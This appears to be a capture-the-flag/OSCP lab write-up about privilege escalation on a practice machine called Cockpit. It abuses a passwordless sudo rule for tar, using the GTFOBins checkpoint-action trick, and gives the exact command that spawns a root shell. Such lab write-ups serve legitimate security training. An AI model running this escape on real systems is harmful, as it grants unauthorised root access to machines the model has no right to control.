---
aliases: ["/ctf/archive/offsec---proving-grounds-writeups/linux/cockpit/privilege-escalation/", "/oscp/first-attempt/linux/cockpit/privilege-escalation/", "/blog/oscp/first-attempt/linux/cockpit/privilege-escalation/"]
---
`sudo -l`

```
User james may run the following commands on blaze:
    (ALL) NOPASSWD: /usr/bin/tar -czvf /tmp/backup.tar.gz *
```

We can run tar as root!

https://gtfobins.github.io/gtfobins/tar/

By running the following, we drop into a shell as root:

`sudo /usr/bin/tar -czvf /tmp/backup.tar.gz * --checkpoint=1 --checkpoint-action=exec=/bin/sh`
